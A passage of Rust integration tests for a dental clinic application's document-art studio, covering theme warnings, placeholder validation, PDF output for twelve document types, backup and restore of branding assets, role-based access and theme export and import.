        let contract_snap = snapshot_of(&issued_record(&fx, contract_doc_id));
        assert_eq!(contract_snap.doc_type, "CONTRATO");
        assert_eq!(contract_snap.format, "A4");
        assert_eq!(contract_snap.theme.preset_id, *preset_id);
        assert!(contract_snap.legal_locks.iter().any(|l| l.contains("rubricas")));

        if idx == 0 {
            fx.core.reset_document_art_override("NOTIFICACAO_B").unwrap();
        }
    }

    // Contrato não aceita formato diferente de A4 (trava legal).
    let bad_contract_format = fx
        .core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "CONTRATO".into(),
            doc_override: DocumentArtOverride {
                page_format: Some("A5".into()),
                ..Default::default()
            },
        })
        .unwrap_err();
    assert_eq!(bad_contract_format.code, codes::VALIDATION);
}

// ---------------------------------------------------------------------------
// 4) Avisos de contraste/opacidade > 12% e marcadores {{...}} nunca impressos
// ---------------------------------------------------------------------------

#[test]
fn warnings_for_contrast_and_watermark_opacity_and_unresolved_placeholders_are_blocked() {
    let fx = setup_fixture();

    // Tema padrão não tem avisos.
    let base = ArtTheme::preset("editorial_clinico").unwrap();
    assert!(base.warnings().is_empty(), "tema padrão não deve ter avisos: {:?}", base.warnings());

    // Contraste baixo + opacidade acima de 12% geram avisos (salvamento permitido, mas alertado).
    let mut risky = ArtTheme::preset("editorial_clinico").unwrap();
    risky.colors.ink = "#DDDDDD".into();
    risky.colors.primary = "#A7D8DB".into();
    risky.colors.muted = "#CCCCCC".into();
    risky.watermark.opacity = 0.15;
    let saved = fx
        .core
        .save_document_art(DocumentArtSaveInput {
            theme: risky.clone(),
            logo_asset_id: None,
            logo_alt_asset_id: None,
        })
        .unwrap();
    assert!(saved.warnings.iter().any(|w| w.contains("Texto (ink) sobre o papel") && w.contains("WCAG")), "{:?}", saved.warnings);
    assert!(saved.warnings.iter().any(|w| w.contains("Texto primário sobre o papel")), "{:?}", saved.warnings);
    assert!(saved.warnings.iter().any(|w| w.contains("Texto secundário (muted)")), "{:?}", saved.warnings);
    assert!(
        saved.warnings.iter().any(|w| w.contains("marca d'água") && w.contains("15%") && w.contains("12%")),
        "deve alertar opacidade > 12%: {:?}",
        saved.warnings
    );

    // Opacidade de 12% (limite) não gera aviso de opacidade; acima de 15% é limitada a 15%.
    let mut edge = ArtTheme::preset("editorial_clinico").unwrap();
    edge.watermark.opacity = 0.12;
    assert!(!edge.warnings().iter().any(|w| w.contains("marca d'água")));
    edge.watermark.opacity = 0.90;
    let clamped = fx
        .core
        .save_document_art(DocumentArtSaveInput {
            theme: edge,
            logo_asset_id: None,
            logo_alt_asset_id: None,
        })
        .unwrap();
    assert!((clamped.theme.watermark.opacity - 0.15).abs() < 1e-6);
    assert!(clamped.warnings.iter().any(|w| w.contains("marca d'água")));

    // Sobrescrita: opacidade fora de 1–15% é rejeitada.
    let bad_opacity = fx
        .core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                watermark_opacity: Some(0.2),
                ..Default::default()
            },
        })
        .unwrap_err();
    assert_eq!(bad_opacity.code, codes::VALIDATION);

    // Marcadores: variável desconhecida ou marcador malformado é rejeitado ao salvar.
    for bad_text in [
        "Fale com {{clinica.desconhecida}}",
        "Marcador aberto {{paciente.nome",
        "Fechado solto }}",
    ] {
        let mut t = ArtTheme::preset("editorial_clinico").unwrap();
        t.footer.custom_text = bad_text.into();
        let err = fx
            .core
            .save_document_art(DocumentArtSaveInput {
                theme: t,
                logo_asset_id: None,
                logo_alt_asset_id: None,
            })
            .unwrap_err();
        assert_eq!(err.code, codes::VALIDATION, "texto inválido aceito: {bad_text}");

        let err_ov = fx
            .core
            .save_document_art_override(DocumentArtOverrideInput {
                doc_type: "RECEITA_SIMPLES".into(),
                doc_override: DocumentArtOverride {
                    intro_text: Some(bad_text.into()),
                    ..Default::default()
                },
            })
            .unwrap_err();
        assert_eq!(err_ov.code, codes::VALIDATION, "sobrescrita inválida aceita: {bad_text}");
    }

    // Resolução de marcadores: variável obrigatória vazia falha; opcionais vazios são aceitos.
    let mut vars = std::collections::BTreeMap::new();
    vars.insert("paciente.nome".to_string(), "Maria da Silva Santos".to_string());
    vars.insert("clinica.telefone".to_string(), String::new());
    vars.insert("paciente.nome_social".to_string(), String::new());
    let resolved = odontoclinic_shared::document_art::resolve_art_template_text(
        "Paciente {{paciente.nome}} {{paciente.nome_social}} — fim",
        &vars,
    )
    .unwrap();
    assert!(resolved.starts_with("Paciente Maria da Silva Santos"));
    assert!(resolved.ends_with("— fim"));
    assert!(!resolved.contains("{{"));
    assert!(!resolved.contains("}}"));
    // Variáveis obrigatórias vazias (CPF/telefone/endereço) bloqueiam a resolução.
    for text in ["Paciente {{paciente.cpf}}", "Contato {{clinica.telefone}}"] {
        let err = odontoclinic_shared::document_art::resolve_art_template_text(text, &vars).unwrap_err();
        assert_eq!(err.code, codes::VALIDATION, "{text}");
        assert!(err.message.contains("Marcador não preenchido"), "{}", err.message);
    }

    // Marcadores válidos com dados disponíveis são resolvidos no PDF, nunca impressos crus.
    let mut ok_theme = ArtTheme::preset("editorial_clinico").unwrap();
    ok_theme.footer.custom_text = "Paciente {{paciente.nome}}".into();
    save_theme(&fx.core, ok_theme, None, None);
    fx.core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                header_text: Some("Paciente: {{paciente.nome}}".into()),
                intro_text: Some("Olá {{paciente.nome}}, segue sua prescrição.".into()),
                closing_text: Some("Atenciosamente, {{dentista.nome}} — {{clinica.telefone}}.".into()),
                seal_text: Some("{{data.hoje}}".into()),
                ..Default::default()
            },
        })
        .unwrap();
    let artifact = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: Some("A5".into()),
        })
        .unwrap();
    let pdf = decode_artifact(&artifact);
    assert!(contains_text(&pdf, "Paciente: Maria Clara de Almeida"));
    assert!(contains_text(&pdf, "Olá Maria Clara de Almeida"));
    assert!(contains_text(&pdf, "Atenciosamente, Dra. Ana Beatriz Souza"));
    assert!(contains_text(&pdf, "15/01/2099"));
    assert!(!contains_text(&pdf, "{{"), "nenhum marcador {{...}} pode ser impresso no PDF");
    assert!(!contains_text(&pdf, "}}"));

    // Marcador não preenchido por falta de dado bloqueia a emissão (não imprime {{...}}).
    let mut clinic = fx.core.get_clinic_settings().unwrap();
    let original_phone = clinic.telefone.clone();
    clinic.telefone = String::new();
    clinic.whatsapp = String::new();
    fx.core.update_clinic_settings(clinic).unwrap();
    fx.core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                intro_text: Some("Contato: {{clinica.telefone}}".into()),
                ..Default::default()
            },
        })
        .unwrap();
    let before = fx.core.list_issued_documents(DocumentFilter { patient_id: None, category: None, date_from: None, date_to: None, signed_mode: None }).unwrap().len();
    let blocked = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap_err();
    assert_eq!(blocked.code, codes::VALIDATION);
    assert!(blocked.message.contains("Marcador não preenchido"), "{}", blocked.message);
    let blocked_issue = fx
        .core
        .issue_document(DocumentIssueInput {
            patient_id: fx.adult.clone(),
            template_id: prescription_template(&fx.core).id.clone(),
            dentist_id: Some(fx.dentist_id.clone()),
            appointment_id: None,
            variables: [
                ("medicamentos".to_string(), "Paracetamol 750 mg.".to_string()),
                ("orientacoes".to_string(), "Tomar após as refeições.".to_string()),
            ]
            .into_iter()
            .collect(),
            signed_mode: "PAPER".into(),
            signature_data: String::new(),
            allergy_acknowledged: false,
        })
        .unwrap_err();
    assert_eq!(blocked_issue.code, codes::VALIDATION);
    let after = fx.core.list_issued_documents(DocumentFilter { patient_id: None, category: None, date_from: None, date_to: None, signed_mode: None }).unwrap().len();
    assert_eq!(before, after, "emissão bloqueada não deve gerar documento");

    // Restaura telefone e remove a sobrescrita com marcador pendente.
    let mut clinic = fx.core.get_clinic_settings().unwrap();
    clinic.telefone = original_phone;
    fx.core.update_clinic_settings(clinic).unwrap();
    fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap();
    let ok = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap();
    assert!(contains_text(&decode_artifact(&ok), "Maria Clara de Almeida"));
    assert!(!contains_text(&decode_artifact(&ok), "{{"));

    // Cor hexadecimal inválida é rejeitada.
    let mut bad_color = ArtTheme::preset("editorial_clinico").unwrap();
    bad_color.colors.primary = "vermelho".into();
    let err = fx
        .core
        .save_document_art(DocumentArtSaveInput {
            theme: bad_color,
            logo_asset_id: None,
            logo_alt_asset_id: None,
        })
        .unwrap_err();
    assert_eq!(err.code, codes::VALIDATION);
}

// ---------------------------------------------------------------------------
// 5) Backup v2 inclui data/assets/branding/ e restaura os arquivos
// ---------------------------------------------------------------------------

#[test]
fn backup_and_restore_preserve_branding_assets_and_active_art() {
    let fx = setup_fixture();
    let logo = upload_png(&fx.core);
    let stored_path = fx.paths.branding_dir.join(&logo.relative_path);
    let stored_bytes = std::fs::read(&stored_path).unwrap();
    assert_eq!(sha256_hex(&stored_bytes), logo.sha256);

    let mut theme = ArtTheme::preset("botanico_suave").unwrap();
    theme.seal_text = "TEMA SALVO NO BACKUP".into();
    save_theme(&fx.core, theme.clone(), Some(&logo.id), None);

    let backup = fx.core.backup_now().unwrap();
    assert!(backup.file_name.ends_with(".ocbackup"));
    let backup_path = fx.paths.backups_dir.join(&backup.file_name);
    assert!(backup_path.is_file());
    let raw = std::fs::read(&backup_path).unwrap();
    assert!(raw.starts_with(b"OCBKP2\0\0"), "backup deve usar o container v2");
    assert!(
        raw.windows(stored_bytes.len()).any(|w| w == stored_bytes.as_slice()),
        "bytes do logo em data/assets/branding/ devem estar embutidos no backup v2"
    );
    assert!(!raw.windows(16).any(|w| w == b"SQLite format 3\0"));

    // Simula perda do arquivo e troca do tema ativo (sem logo) após o backup.
    std::fs::remove_file(&stored_path).unwrap();
    assert!(!stored_path.exists());
    save_theme(&fx.core, ArtTheme::preset("economico_pb").unwrap(), None, None);
    let mutated = fx.core.document_art_state().unwrap();
    assert!(mutated.logo_asset_id.is_none());
    assert_eq!(mutated.theme.preset_id, "economico_pb");
    // Sem o arquivo, gerar com o logo referenciado falharia; o tema atual não referencia mais.
    let before_restore = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "ATESTADOS_DECLARACOES".into(),
            page_format: None,
        })
        .unwrap();
    assert_eq!(count_ascii(&decode_artifact(&before_restore), "/Subtype /Image"), 0);

    // Restaura o backup: banco + arquivos de branding voltam ao estado do backup.
    let report = fx
        .core
        .restore_backup(RestoreBackupInput {
            file_name: backup.file_name.clone(),
        })
        .unwrap();
    assert!(report.integrity_ok);
    assert!(stored_path.is_file(), "arquivo de branding deve ser restaurado em data/assets/branding/");
    let restored_bytes = std::fs::read(&stored_path).unwrap();
    assert_eq!(restored_bytes, stored_bytes);
    assert_eq!(sha256_hex(&restored_bytes), logo.sha256);

    let state = fx.core.document_art_state().unwrap();
    assert_eq!(state.theme.preset_id, "botanico_suave");
    assert_eq!(state.theme.seal_text, "TEMA SALVO NO BACKUP");
    assert_eq!(state.logo_asset_id.as_deref(), Some(logo.id.as_str()));
    assert_eq!(state.assets.len(), 1);
    assert_eq!(state.assets[0].sha256, logo.sha256);
    assert_eq!(fx.storage.read_branding_asset(&logo.relative_path).unwrap(), stored_bytes);
    assert!(fx.core.branding_asset_data_url(&logo.id).unwrap().starts_with("data:image/png;base64,"));

    // PDF de teste pós-restauração usa o logo restaurado.
    let after_restore = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "ATESTADOS_DECLARACOES".into(),
            page_format: None,
        })
        .unwrap();
    assert!(count_ascii(&decode_artifact(&after_restore), "/Subtype /Image") >= 1);

    // Auditoria registra RESTORE e o backup pré-restauração é criado.
    assert!(report.pre_restore_backup.is_some());
    let audit = fx.core.list_audit(100).unwrap();
    assert!(audit.events.iter().any(|e| e.action == "RESTORE"));
}

// ---------------------------------------------------------------------------
// 6) RBAC: Admin e Dentista editam artes/logo; Recepção só imprime com arte ativa
// ---------------------------------------------------------------------------

#[test]
fn rbac_only_admin_and_dentist_manage_art_reception_prints_with_active_art() {
    let fx = setup_fixture();
    let logo = upload_png(&fx.core);

    let mut theme = ArtTheme::preset("editorial_clinico").unwrap();
    theme.seal_text = "ARTE ATIVA".into();
    save_theme(&fx.core, theme, Some(&logo.id), None);
    let issued = issue_prescription(&fx.core, &fx.adult, &fx.dentist_id);
    let issued_pdf_before = fx.core.document_pdf(&issued.id).unwrap();
    let issued_bytes = decode_pdf(&issued_pdf_before);
    assert!(contains_text(&issued_bytes, "ARTE ATIVA"));
    assert_eq!(snapshot_of(&issued_record(&fx, &issued.id)).theme.seal_text, "ARTE ATIVA");

    // ---- Recepção ----
    switch_to(&fx.core, "carla", RECEPCAO_PW);
    let state = fx.core.document_art_state().unwrap();
    assert!(!state.can_manage, "Recepção não pode gerenciar artes");
    assert_eq!(state.theme.seal_text, "ARTE ATIVA", "Recepção enxerga a arte ativa");
    // Consegue visualizar o logo para prévia/impressão.
    assert!(fx.core.branding_asset_data_url(&logo.id).unwrap().starts_with("data:image/png;base64,"));
    // Consegue imprimir/baixar o documento já emitido com a arte ativa (snapshot imutável).
    let pdf_as_reception = fx.core.document_pdf(&issued.id).unwrap();
    assert_eq!(pdf_as_reception.pdf_base64, issued_pdf_before.pdf_base64);
    assert_eq!(pdf_as_reception.pdf_sha256, issued_pdf_before.pdf_sha256);

    // Não pode alterar artes, logo, sobrescritas nem importar/exportar.
    let save_denied = fx
        .core
        .save_document_art(DocumentArtSaveInput {
            theme: ArtTheme::preset("economico_pb").unwrap(),
            logo_asset_id: None,
            logo_alt_asset_id: None,
        })
        .unwrap_err();
    assert_eq!(save_denied.code, codes::FORBIDDEN);
    let upload_denied = fx
        .core
        .upload_branding_logo(BrandingLogoUploadInput {
            file_name: "logo.png".into(),
            mime_type: "image/png".into(),
            data_base64: PNG_B64.into(),
        })
        .unwrap_err();
    assert_eq!(upload_denied.code, codes::FORBIDDEN);
    let override_denied = fx
        .core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                custom_title: Some("Título não autorizado".into()),
                ..Default::default()
            },
        })
        .unwrap_err();
    assert_eq!(override_denied.code, codes::FORBIDDEN);
    assert_eq!(
        fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap_err().code,
        codes::FORBIDDEN
    );
    assert_eq!(fx.core.export_document_art().unwrap_err().code, codes::FORBIDDEN);
    assert_eq!(
        fx.core
            .import_document_art(DocumentArtImportInput {
                theme_json: serde_json::to_string(&serde_json::json!({ "theme": ArtTheme::default() })).unwrap(),
                overrides_json: None,
            })
            .unwrap_err()
            .code,
        codes::FORBIDDEN
    );
    // Recepção não emite documentos (sem documents.issue) nem gera PDFs de teste.
    assert_eq!(
        fx.core
            .generate_document_art_test_pdf(DocumentArtTestPdfInput {
                doc_type: "RECEITA_SIMPLES".into(),
                page_format: None,
            })
            .unwrap_err()
            .code,
        codes::FORBIDDEN
    );
    let reception_issue = fx
        .core
        .issue_document(DocumentIssueInput {
            patient_id: fx.adult.clone(),
            template_id: prescription_template(&fx.core).id.clone(),
            dentist_id: Some(fx.dentist_id.clone()),
            appointment_id: None,
            variables: [
                ("medicamentos".to_string(), "Paracetamol 750 mg.".to_string()),
                ("orientacoes".to_string(), "Tomar após as refeições.".to_string()),
            ]
            .into_iter()
            .collect(),
            signed_mode: "PAPER".into(),
            signature_data: String::new(),
            allergy_acknowledged: false,
        })
        .unwrap_err();
    assert_eq!(reception_issue.code, codes::FORBIDDEN);

    // Estado da arte intacto após tentativas da recepção.
    assert_eq!(fx.storage.load_active_art_profile().unwrap().unwrap().name, "Editorial Clínico");

    // ---- Dentista ----
    switch_to(&fx.core, "beatriz", DENTISTA_PW);
    let dent_state = fx.core.document_art_state().unwrap();
    assert!(dent_state.can_manage, "Dentista pode gerenciar artes");
    let logo_dent = upload_png(&fx.core);
    let mut dent_theme = ArtTheme::preset("classico_institucional").unwrap();
    dent_theme.rubrica_text = "Rubrica Dra. Beatriz".into();
    let saved_dent = save_theme(&fx.core, dent_theme, Some(&logo_dent.id), None);
    assert_eq!(saved_dent.theme.preset_id, "classico_institucional");
    let ov_state = fx
        .core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                custom_title: Some("Receituário da Dra. Beatriz".into()),
                show_watermark: Some(false),
                ..Default::default()
            },
        })
        .unwrap();
    assert!(ov_state.overrides.iter().any(|o| o.doc_type == "RECEITA_SIMPLES"));
    let exported = fx.core.export_document_art().unwrap();
    assert_eq!(exported.schema, 1);
    assert!(exported.file_name.ends_with(".json"));
    assert!(exported.theme_json.contains("classico_institucional"));
    assert!(exported.overrides_json.contains("Receituário da Dra. Beatriz"));
    let test_pdf = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap();
    let test_bytes = decode_artifact(&test_pdf);
    assert!(contains_text(&test_bytes, "Receituário da Dra. Beatriz"));
    assert!(!contains_text(&test_bytes, "{{"));

    // Dentista emite documento com a arte ativa e o snapshot registra o tema vigente.
    let issued_dent = issue_prescription(&fx.core, &fx.adult, &fx.dentist_id);
    let snap_dent = snapshot_of(&issued_record(&fx, &issued_dent.id));
    assert_eq!(snap_dent.theme.preset_id, "classico_institucional");
    assert_eq!(snap_dent.title, "Receituário da Dra. Beatriz");
    assert_eq!(
        fx.storage.find_issued_document_by_id(Uuid::parse_str(&issued_dent.id).unwrap()).unwrap().unwrap().logo_asset_sha256.as_deref(),
        Some(logo_dent.sha256.as_str())
    );

    // Importar o tema exportado funciona para o dentista e restaura sobrescritas.
    let imported = fx
        .core
        .import_document_art(DocumentArtImportInput {
            theme_json: exported.theme_json.clone(),
            overrides_json: Some(exported.overrides_json.clone()),
        })
        .unwrap();
    assert_eq!(imported.theme.preset_id, "classico_institucional");
    assert!(imported.overrides.iter().any(|o| o.doc_type == "RECEITA_SIMPLES"));
    // Asset de logo existente é preservado na importação.
    assert_eq!(imported.logo_asset_id.as_deref(), Some(logo_dent.id.as_str()));
    let reset = fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap();
    assert!(!reset.overrides.iter().any(|o| o.doc_type == "RECEITA_SIMPLES"));

    // Administrador volta a gerenciar.
    switch_to(&fx.core, "admin", ADMIN_PW);
    assert!(fx.core.document_art_state().unwrap().can_manage);
    fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap();
}

// ---------------------------------------------------------------------------
// 7) Estúdio: 12 tipos, formatos, export/import e PDF do orçamento
// ---------------------------------------------------------------------------

#[test]
fn studio_test_pdf_supports_all_types_formats_and_export_import_roundtrip() {
    let fx = setup_fixture();
    let logo = upload_png(&fx.core);
    let mut theme = ArtTheme::preset("editorial_clinico").unwrap();
    theme.footer.custom_text = "{{clinica.nome}} · {{clinica.telefone}}".into();
    save_theme(&fx.core, theme, Some(&logo.id), None);

    let state = fx.core.document_art_state().unwrap();
    assert_eq!(state.doc_types.len(), 12, "estúdio deve expor os 12 tipos de documento");
    assert_eq!(state.presets.len(), 5, "estúdio deve expor os 5 presets");
    assert!(state.presets.iter().any(|p| p.id == "editorial_clinico" && p.name == "Editorial Clínico"));
    assert!(state.presets.iter().any(|p| p.id == "economico_pb" && p.theme.font_family == "SANS"));

    // Todos os 12 tipos geram PDF válido no formato padrão.
    for dt in &state.doc_types {
        let artifact = fx
            .core
            .generate_document_art_test_pdf(DocumentArtTestPdfInput {
                doc_type: dt.doc_type.clone(),
                page_format: None,
            })
            .unwrap_or_else(|e| panic!("tipo {} falhou: {}", dt.doc_type, e.message));
        let bytes = decode_artifact(&artifact);
        assert!(bytes.starts_with(b"%PDF-"), "tipo {} não gerou PDF", dt.doc_type);
        assert!(artifact.page_count >= 1, "tipo {} sem páginas", dt.doc_type);
        assert_eq!(artifact.pdf_sha256.len(), 64);
        assert!(contains_text(&bytes, "Maria Clara de Almeida"), "tipo {} sem paciente", dt.doc_type);
        assert!(!contains_text(&bytes, "{{"), "tipo {} imprimiu marcador cru", dt.doc_type);
        if dt.doc_type == "CONTRATO" {
            let count = count_ascii(&bytes, "Rubrica Contratante");
            assert_eq!(count, artifact.page_count as usize, "rubricas em todas as páginas do contrato");
        }
        if dt.doc_type == "TCLE" {
            assert!(contains_text(&bytes, "9. Declaro que li e compreendi este termo"));
        }
        if dt.doc_type == "NOTIFICACAO_B" {
            assert!(artifact.page_count >= 1);
            assert!(contains_text(&bytes, "SNCR"));
            assert!(contains_text(&bytes, "1ª via - Retenção pela Farmácia"));
            assert!(contains_text(&bytes, "2ª via Paciente"));
        }
    }

    // Formato A4_2UP da receita simples e formatos alternativos dos tipos permitidos.
    let two_up = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: Some("A4_2UP".into()),
        })
        .unwrap();
    assert_eq!(two_up.page_count, 1, "duas vias A5 lado a lado cabem em uma folha A4");
    let two_up_bytes = decode_artifact(&two_up);
    assert!(two_up_bytes.starts_with(b"%PDF-"));
    assert!(contains_text(&two_up_bytes, "Receituário odontológico"));
    let a4 = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "ATESTADOS_DECLARACOES".into(),
            page_format: Some("A4".into()),
        })
        .unwrap();
    assert_eq!(a4.page_count, 1);
    let receita_a4 = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: Some("A4".into()),
        })
        .unwrap();
    assert_eq!(receita_a4.page_count, 1);
    // Formato não permitido para o tipo é ignorado/sobrescrito pela trava (não quebra).
    let contrato_locked = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "CONTRATO".into(),
            page_format: Some("A5".into()),
        })
        .unwrap();
    assert!(contrato_locked.page_count >= 1);

    // Tipo inválido é rejeitado.
    let invalid = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "TIPO_INEXISTENTE".into(),
            page_format: None,
        })
        .unwrap_err();
    assert_eq!(invalid.code, codes::VALIDATION);

    // Sobrescrita por tipo com textos padrão e todas as variáveis resolvidas.
    fx.core
        .save_document_art_override(DocumentArtOverrideInput {
            doc_type: "RECEITA_SIMPLES".into(),
            doc_override: DocumentArtOverride {
                page_format: Some("A4".into()),
                custom_title: Some("Receituário de {{paciente.nome}}".into()),
                seal_text: Some("{{clinica.nome}}".into()),
                show_watermark: Some(false),
                show_curves: Some(false),
                contact_in_header: Some(true),
                contact_in_footer: Some(false),
                header_text: Some("Paciente: {{paciente.nome}} · CPF {{paciente.cpf}}".into()),
                intro_text: Some("Endereço: {{paciente.endereco}}".into()),
                closing_text: Some("{{dentista.nome}} · {{dentista.cro_uf}} · {{clinica.rt_nome}} · {{clinica.rt_cro}} · {{clinica.epao}} · {{clinica.cnpj}} · {{data.extenso}}".into()),
                footer_text: Some("{{clinica.nome}} — {{clinica.telefone}}".into()),
                watermark_opacity: Some(0.08),
            },
        })
        .unwrap();
    let custom = fx
        .core
        .generate_document_art_test_pdf(DocumentArtTestPdfInput {
            doc_type: "RECEITA_SIMPLES".into(),
            page_format: None,
        })
        .unwrap();
    let custom_bytes = decode_artifact(&custom);
    assert!(contains_text(&custom_bytes, "Receituário de Maria Clara de Almeida"));
    assert!(contains_text(&custom_bytes, "Paciente: Maria Clara de Almeida · CPF 529.982.247-25"));
    assert!(contains_text(&custom_bytes, "Endereço: Av. Paulista"));
    assert!(contains_text(&custom_bytes, "Dra. Ana Beatriz Souza · CRO-SP 12345"));
    assert!(contains_text(&custom_bytes, "EPAO-123"));
    assert!(contains_text(&custom_bytes, "11.222.333/0001-81"));
    // O texto de encerramento quebra em duas linhas: "15 de" + "janeiro de 2099".
    assert!(contains_text(&custom_bytes, "janeiro de 2099"), "data por extenso deve ser resolvida");
    assert!(contains_text(&custom_bytes, "15 de"), "dia da data por extenso deve ser resolvido");
    assert!(!contains_text(&custom_bytes, "{{"));

    // Exportar → mutar → importar restaura tema e sobrescritas.
    let exported = fx.core.export_document_art().unwrap();
    assert!(exported.exported_at.starts_with("2099-01-15"));
    save_theme(&fx.core, ArtTheme::preset("economico_pb").unwrap(), None, None);
    fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap();
    let after_mutation = fx.core.document_art_state().unwrap();
    assert_eq!(after_mutation.theme.preset_id, "economico_pb");
    assert!(after_mutation.overrides.is_empty());

    let imported = fx
        .core
        .import_document_art(DocumentArtImportInput {
            theme_json: exported.theme_json.clone(),
            overrides_json: Some(exported.overrides_json.clone()),
        })
        .unwrap();
    assert_eq!(imported.theme.preset_id, "editorial_clinico");
    assert_eq!(imported.theme.footer.custom_text, "{{clinica.nome}} · {{clinica.telefone}}");
    assert_eq!(imported.logo_asset_id.as_deref(), Some(logo.id.as_str()));
    let ov = imported
        .overrides
        .iter()
        .find(|o| o.doc_type == "RECEITA_SIMPLES")
        .expect("sobrescrita importada deve existir");
    assert_eq!(ov.doc_override.page_format.as_deref(), Some("A4"));
    assert_eq!(ov.doc_override.custom_title.as_deref(), Some("Receituário de {{paciente.nome}}"));
    assert_eq!(ov.doc_override.watermark_opacity, Some(0.08));

    // Importação descarta ids de logo inexistentes nesta instalação (portabilidade).
    let mut portable_json: serde_json::Value = serde_json::from_str(&exported.theme_json).unwrap();
    portable_json["logo_asset_id"] = json!(Uuid::new_v4().to_string());
    portable_json["logo_alt_asset_id"] = json!(Uuid::new_v4().to_string());
    let imported_portable = fx
        .core
        .import_document_art(DocumentArtImportInput {
            theme_json: serde_json::to_string(&portable_json).unwrap(),
            overrides_json: None,
        })
        .unwrap();
    assert!(imported_portable.logo_asset_id.is_none());
    assert!(imported_portable.logo_alt_asset_id.is_none());
    assert!(imported_portable.overrides.is_empty());

    // Importação inválida é rejeitada.
    let bad_import = fx
        .core
        .import_document_art(DocumentArtImportInput {
            theme_json: "{isto não é json".into(),
            overrides_json: None,
        })
        .unwrap_err();
    assert_eq!(bad_import.code, codes::VALIDATION);

    // ---- PDF do orçamento/plano de tratamento com miniaturas e totais em centavos ----
    fx.core.reset_document_art_override("RECEITA_SIMPLES").unwrap();
    let budget = fx
        .core
        .save_budget(BudgetInput {
            id: None,
            patient_id: fx.adult.clone(),
            dentist_id: fx.dentist_id.clone(),
            title: "Plano de tratamento — Dona Maria".into(),
            notes: "Inclui restauração do elemento 16.".into(),
            valid_until: "2099-12-31".into(),
            global_discount_type: None,
            global_discount_value: 0,
        })
        .unwrap();
    let plan = fx
        .core
        .save_budget_plan(BudgetPlanInput {
            id: None,
            budget_id: budget.id.clone(),
            name: "Plano principal".into(),
            discount_type: None,
            discount_value: 0,
            installment_count: 2,
        })
        .unwrap();
    let plan_id = plan.plans[0].id.clone();
    let with_item = fx
        .core
        .save_budget_item(BudgetItemInput {
            id: None,
            plan_id,
            procedure_id: fx.proc1.clone(),
            dentist_id: Some(fx.dentist_id.clone()),
            unit_price_cents: Some(32_000),
            discount_cents: 0,
            tooth_code: "16".into(),
            surfaces: vec!["O".into()],
            notes: "Restauração oclusal".into(),
        })
        .unwrap();
    assert_eq!(with_item.plans[0].subtotal_cents, 32_000);

    let budget_pdf = fx.core.generate_budget_pdf(&budget.id).unwrap();
    let budget_bytes = decode_artifact(&budget_pdf);
    assert!(budget_bytes.starts_with(b"%PDF-"));
    assert!(budget_pdf.page_count >= 1);
    assert!(contains_text(&budget_bytes, "Plano de tratamento"));
    assert!(contains_text(&budget_bytes, "Dona Maria"));
    assert!(contains_text(&budget_bytes, "Maria da Silva Santos"));
    assert!(contains_text(&budget_bytes, "Plano principal"));
    assert!(contains_text(&budget_bytes, "16"));
    assert!(contains_text(&budget_bytes, "320,00"));
    assert!(contains_text(&budget_bytes, "Clínica Sorriso"));
    assert!(!contains_text(&budget_bytes, "{{"));

    // A recepção (budgets.view) também consegue gerar o PDF do orçamento com a arte ativa.
    switch_to(&fx.core, "carla", RECEPCAO_PW);
    let budget_pdf_reception = fx.core.generate_budget_pdf(&budget.id).unwrap();
    assert!(budget_pdf_reception.pdf_base64.len() > 1000);
}
